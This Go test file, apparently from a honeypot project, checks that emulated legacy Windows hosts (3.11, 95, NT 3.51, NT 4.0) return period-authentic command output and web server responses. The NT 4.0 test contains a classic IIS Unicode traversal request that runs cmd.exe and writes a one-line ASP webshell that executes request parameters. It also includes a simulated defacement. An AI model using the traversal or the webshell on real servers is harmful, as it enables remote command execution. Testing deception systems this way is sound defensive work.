package windows11

import (
	"bytes"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestWindows311Flavor(t *testing.T) {
	e, err := NewWin311(nil, Config{})
	if err != nil {
		t.Fatalf("NewWin311: %v", err)
	}
	info := e.Info()
	if info.Name != "windows-311" || info.Hostname != "WORKGRP-486" || !info.SupportsTelnet() || info.UseLegacySunSSH {
		t.Fatalf("unexpected Info: %+v", info)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "user", Group: "WORKGROUP"}
	run := func(cmd string) (int, string, string) {
		var out, errBuf bytes.Buffer
		s := e.newCmdSession(fsys, "/C/WINDOWS", nil)
		code := s.execLine(t.Context(), cmd, strings.NewReader(""), &out, &errBuf)
		return code, out.String(), errBuf.String()
	}

	for _, tc := range []struct {
		cmd  string
		want string
	}{
		{"ver", "MS-DOS Version 6.22"},
		{"mem", "640K"},
		{"mem", "8192K"},
		{"type C:\\AUTOEXEC.BAT", "SMARTDRV.EXE"},
		{"type C:\\TRUMPET\\TRUMPWSK.INI", "192.168.1.31"},
		{"ipconfig /all", "Windows TCP/IP-32 Configuration"},
		{"netstat -ano", "0.0.0.0:23"},
		{"netstat -ano", "0.0.0.0:80"},
		{"route print", "3Com EtherLink III"},
	} {
		code, out, errOut := run(tc.cmd)
		if code != 0 || !strings.Contains(out, tc.want) {
			t.Errorf("%q => code=%d out=%q err=%q, want %q", tc.cmd, code, out, errOut, tc.want)
		}
	}

	for _, missing := range []string{"whoami", "powershell", "curl", "systeminfo", "tasklist", "winipcfg", "uname -a"} {
		code, _, errOut := run(missing)
		if code == 0 || !strings.Contains(errOut, "Bad command or file name") {
			t.Errorf("%q => code=%d err=%q, want Bad command or file name", missing, code, errOut)
		}
	}

	sites := e.WebSites()
	if len(sites) != 1 || sites[0].Port != 80 || sites[0].TLS {
		t.Fatalf("windows-311 sites = %+v, want port 80 HTTP only", sites)
	}
	resp := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://workgrp-486/", http.NoBody), nil, nil)
	if resp.Status != http.StatusOK || !strings.Contains(resp.Header.Get("Server"), "WinHTTPD/1.4") ||
		resp.Header.Get("MIME-Version") != "1.0" ||
		!strings.Contains(string(resp.Body), "Windows for Workgroups 3.11") {
		t.Errorf("GET / => status=%d server=%q mime=%q body=%q", resp.Status, resp.Header.Get("Server"), resp.Header.Get("MIME-Version"), resp.Body)
	}
	nf := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://workgrp-486/missing.htm", http.NoBody), nil, nil)
	if nf.Status != http.StatusNotFound || !strings.Contains(string(nf.Body), "<H1>404 Not Found</H1>") {
		t.Errorf("WinHTTPD 404 => status=%d body=%q", nf.Status, nf.Body)
	}
	cgiWin := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://workgrp-486/cgi-win/win-c-sample.exe", http.NoBody), nil, nil)
	if cgiWin.Status != http.StatusOK || !strings.Contains(string(cgiWin.Body), "CGI-WIN OK") {
		t.Errorf("WinHTTPD /cgi-win/ => status=%d body=%q", cgiWin.Status, cgiWin.Body)
	}
	// Editing C:\HTTPD\HTDOCS\INDEX.HTM in VFS is reflected on GET /.
	if err := fsys.WriteFile(webapp.VFSPath(`C:\HTTPD\HTDOCS\INDEX.HTM`), []byte("<HTML><BODY>defaced-311</BODY></HTML>"), 0o644, false); err != nil {
		t.Fatalf("write INDEX.HTM: %v", err)
	}
	defReq := webapp.WithFileReader(httptest.NewRequest(http.MethodGet, "http://workgrp-486/", http.NoBody), func(_, p string) ([]byte, error) {
		return fsys.ReadFile(p)
	})
	if defResp := sites[0].App.Respond(defReq, nil, nil); !strings.Contains(string(defResp.Body), "defaced-311") {
		t.Errorf("WinHTTPD VFS overwrite not served: %q", defResp.Body)
	}
}

func TestWindows95Flavor(t *testing.T) {
	e, err := NewWin95(nil, Config{})
	if err != nil {
		t.Fatalf("NewWin95: %v", err)
	}
	info := e.Info()
	if info.Name != "windows-95" || info.Hostname != "DESKTOP-95" || !info.SupportsTelnet() {
		t.Fatalf("unexpected Info: %+v", info)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "user", Group: "WORKGROUP"}
	run := func(cmd string) (int, string, string) {
		var out, errBuf bytes.Buffer
		s := e.newCmdSession(fsys, "/C/WINDOWS", nil)
		code := s.execLine(t.Context(), cmd, strings.NewReader(""), &out, &errBuf)
		return code, out.String(), errBuf.String()
	}

	for _, tc := range []struct {
		cmd  string
		want string
	}{
		{"ver", "Windows 95. [Version 4.00.1111]"},
		{"mem", "32768K"},
		{"winipcfg", "Windows 95 IP Configuration"},
		{"ipconfig /all", "Intel EtherExpress PRO/100B"},
		{"netstat -ano", "0.0.0.0:23"},
		{"type C:\\WINDOWS\\SYSTEM.INI", "Explorer.exe"},
	} {
		code, out, errOut := run(tc.cmd)
		if code != 0 || !strings.Contains(out, tc.want) {
			t.Errorf("%q => code=%d out=%q err=%q, want %q", tc.cmd, code, out, errOut, tc.want)
		}
	}

	for _, missing := range []string{"whoami", "powershell", "sc query", "wmic os"} {
		code, _, errOut := run(missing)
		if code == 0 || !strings.Contains(errOut, "Bad command or file name") {
			t.Errorf("%q => code=%d err=%q, want Bad command or file name", missing, code, errOut)
		}
	}

	sites := e.WebSites()
	if len(sites) != 1 || sites[0].Port != 80 {
		t.Fatalf("windows-95 sites = %+v, want port 80 HTTP", sites)
	}
	resp := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://desktop-95/", http.NoBody), nil, nil)
	if resp.Status != http.StatusOK || resp.Header.Get("Server") != "Microsoft-PWS-95/4.0" ||
		resp.Header.Get("Accept-Ranges") != "bytes" || !strings.Contains(resp.Header.Get("Content-Location"), "Default.htm") {
		t.Errorf("GET / => status=%d headers=%v", resp.Status, resp.Header)
	}
	vti := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://desktop-95/_vti_inf.html", http.NoBody), nil, nil)
	if vti.Status != http.StatusOK || !strings.Contains(string(vti.Body), "FPVersion=") {
		t.Errorf("PWS /_vti_inf.html => status=%d body=%q", vti.Status, vti.Body)
	}
	brws := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://desktop-95/iissamples/exair/howitworks/codebrws.asp", http.NoBody), nil, nil)
	if brws.Status != http.StatusOK || !strings.Contains(brws.Header.Get("Set-Cookie"), "ASPSESSIONID") {
		t.Errorf("PWS codebrws.asp => status=%d headers=%v", brws.Status, brws.Header)
	}
}

func TestWindowsNT351Flavor(t *testing.T) {
	e, err := NewNT351(nil, Config{})
	if err != nil {
		t.Fatalf("NewNT351: %v", err)
	}
	info := e.Info()
	if info.Name != "windows-nt-351" || info.Hostname != "NT351-SRV01" || !info.SupportsTelnet() || info.UseLegacySunSSH {
		t.Fatalf("unexpected Info: %+v", info)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "Administrator", Group: "Administrators"}
	run := func(cmd string) (int, string, string) {
		var out, errBuf bytes.Buffer
		s := e.newCmdSession(fsys, "/C/WINNT35/system32", nil)
		code := s.execLine(t.Context(), cmd, strings.NewReader(""), &out, &errBuf)
		return code, out.String(), errBuf.String()
	}

	for _, tc := range []struct {
		cmd  string
		want string
	}{
		{"ver", "Windows NT Version 3.51"},
		{"srvinfo", "Microsoft Windows NT Server 3.51"},
		{"tlist", "inetinfo.exe"},
		{"tlist", "tlntsvr.exe"},
		{"at", "NTBACKUP Weekly Tape Job"},
		{"ipconfig /all", "Windows NT IP Configuration"},
		{"sc query", "SERVICE_NAME: TlntSvr"},
		{"net share", `C:\WINNT35`},
	} {
		code, out, errOut := run(tc.cmd)
		if code != 0 || !strings.Contains(out, tc.want) {
			t.Errorf("%q => code=%d out=%q err=%q, want %q", tc.cmd, code, out, errOut, tc.want)
		}
	}

	for _, missing := range []string{"powershell", "systeminfo", "tasklist", "wmic os", "mem"} {
		code, _, errOut := run(missing)
		if code == 0 || !strings.Contains(errOut, "The name specified is not recognized") {
			t.Errorf("%q => code=%d err=%q, want NT unrecognized", missing, code, errOut)
		}
	}

	sites := e.WebSites()
	if len(sites) != 1 || sites[0].Port != 80 {
		t.Fatalf("windows-nt-351 sites = %+v, want port 80 HTTP", sites)
	}
	resp := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://nt351-srv01/", http.NoBody), nil, nil)
	if resp.Status != http.StatusOK || resp.Header.Get("Server") != "Microsoft-IIS/1.0" || resp.Header.Get("Accept-Ranges") != "" {
		t.Errorf("GET / => status=%d headers=%v", resp.Status, resp.Header)
	}
	if lm := resp.Header.Get("Last-Modified"); !strings.Contains(lm, "1996") {
		t.Errorf("IIS 1.0 Last-Modified = %q, want 1996 period-authentic timestamp", lm)
	}
	// IIS 1.0 predated ASP; /default.asp must return 404, while /scripts/*.bat and .idc work.
	if asp := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://nt351-srv01/default.asp", http.NoBody), nil, nil); asp.Status != http.StatusNotFound {
		t.Errorf("IIS 1.0 /default.asp => %d, want 404", asp.Status)
	}
	idc := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://nt351-srv01/scripts/samples/sample.idc", http.NoBody), nil, nil)
	if idc.Status != http.StatusOK || !strings.Contains(string(idc.Body), "Error Performing Query") {
		t.Errorf("IIS 1.0 .idc => status=%d body=%q", idc.Status, idc.Body)
	}
	bat := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, "http://nt351-srv01/scripts/test.bat", http.NoBody), nil, func(_, _, cmd string) (string, string) {
		_, out, errOut := run(cmd)
		return out, errOut
	})
	if bat.Status != http.StatusOK || !strings.Contains(string(bat.Body), "Windows NT Version 3.51") {
		t.Errorf("IIS 1.0 /scripts/test.bat => status=%d body=%q", bat.Status, bat.Body)
	}
}

func TestWindowsNT40Flavor(t *testing.T) {
	e, err := NewNT40(nil, Config{})
	if err != nil {
		t.Fatalf("NewNT40: %v", err)
	}
	info := e.Info()
	if info.Name != "windows-nt-40" || info.Hostname != "NT4-PDC01" || !info.SupportsTelnet() {
		t.Fatalf("unexpected Info: %+v", info)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "Administrator", Group: "Administrators"}
	run := func(cmd string) (int, string, string) {
		var out, errBuf bytes.Buffer
		s := e.newCmdSession(fsys, "/C/WINNT/system32", nil)
		code := s.execLine(t.Context(), cmd, strings.NewReader(""), &out, &errBuf)
		return code, out.String(), errBuf.String()
	}

	for _, tc := range []struct {
		cmd  string
		want string
	}{
		{"ver", "Windows NT Version 4.0"},
		{"srvinfo", "Build = 1381"},
		{"tlist", "inetinfo.exe"},
		{"at", "IIS Log Archive"},
		{"ipconfig /all", "Intel PRO/100+ Management Adapter"},
		{"netstat -ano", "0.0.0.0:23"},
		{"netstat -ano", "0.0.0.0:443"},
		{"net share", `C:\WINNT`},
	} {
		code, out, errOut := run(tc.cmd)
		if code != 0 || !strings.Contains(out, tc.want) {
			t.Errorf("%q => code=%d out=%q err=%q, want %q", tc.cmd, code, out, errOut, tc.want)
		}
	}

	sites := e.WebSites()
	if len(sites) != 2 || sites[0].Port != 80 || sites[1].Port != 443 || !sites[1].TLS {
		t.Fatalf("windows-nt-40 sites = %+v, want 80 + 443 TLS", sites)
	}
	app := sites[0].App
	resp := app.Respond(httptest.NewRequest(http.MethodGet, "http://nt4-pdc01/", http.NoBody), nil, nil)
	if resp.Status != http.StatusOK || resp.Header.Get("Server") != "Microsoft-IIS/4.0" ||
		resp.Header.Get("Accept-Ranges") != "bytes" || !strings.Contains(resp.Header.Get("Content-Location"), "Default.htm") {
		t.Errorf("GET / => status=%d headers=%v", resp.Status, resp.Header)
	}
	rds := app.Respond(httptest.NewRequest(http.MethodPost, "http://nt4-pdc01/msadc/msadcs.dll", http.NoBody), nil, nil)
	if rds.Status != http.StatusOK || rds.Header.Get("Content-Type") != "application/x-varg" {
		t.Errorf("IIS 4.0 msadcs.dll => status=%d ct=%q", rds.Status, rds.Header.Get("Content-Type"))
	}
	ida := app.Respond(httptest.NewRequest(http.MethodGet, "http://nt4-pdc01/default.ida?NNNN", http.NoBody), nil, nil)
	if ida.Status != http.StatusInternalServerError {
		t.Errorf("IIS 4.0 .ida => status=%d, want 500", ida.Status)
	}

	// Classic IIS 4.0 Unicode traversal executes in emulated NT 4.0 cmd.exe.
	travReq := httptest.NewRequest(http.MethodGet, "http://nt4-pdc01/scripts/..%c0%af../winnt/system32/cmd.exe?/c+ver", http.NoBody)
	travResp := app.Respond(travReq, nil, func(_, _, cmd string) (string, string) {
		_, out, errOut := run(cmd)
		return out, errOut
	})
	if travResp.Status != http.StatusOK || !strings.Contains(string(travResp.Body), "Windows NT Version 4.0") {
		t.Errorf("IIS 4.0 traversal => status=%d body=%q", travResp.Status, travResp.Body)
	}

	// ASP webshell dropped in wwwroot executes commands.
	if err := fsys.WriteFile(webapp.VFSPath(`C:\Inetpub\wwwroot\sh.asp`), []byte(`<% CreateObject("WScript.Shell").Run(Request("c")) %>`), 0o644, false); err != nil {
		t.Fatalf("write sh.asp: %v", err)
	}
	aspReq := webapp.WithFileReader(httptest.NewRequest(http.MethodGet, "http://nt4-pdc01/sh.asp?c=hostname", http.NoBody), func(_, p string) ([]byte, error) {
		return fsys.ReadFile(p)
	})
	aspResp := app.Respond(aspReq, nil, func(_, _, cmd string) (string, string) {
		_, out, errOut := run(cmd)
		return out, errOut
	})
	if !strings.Contains(string(aspResp.Body), "NT4-PDC01") {
		t.Errorf("ASP webshell => body=%q, want NT4-PDC01", aspResp.Body)
	}
}
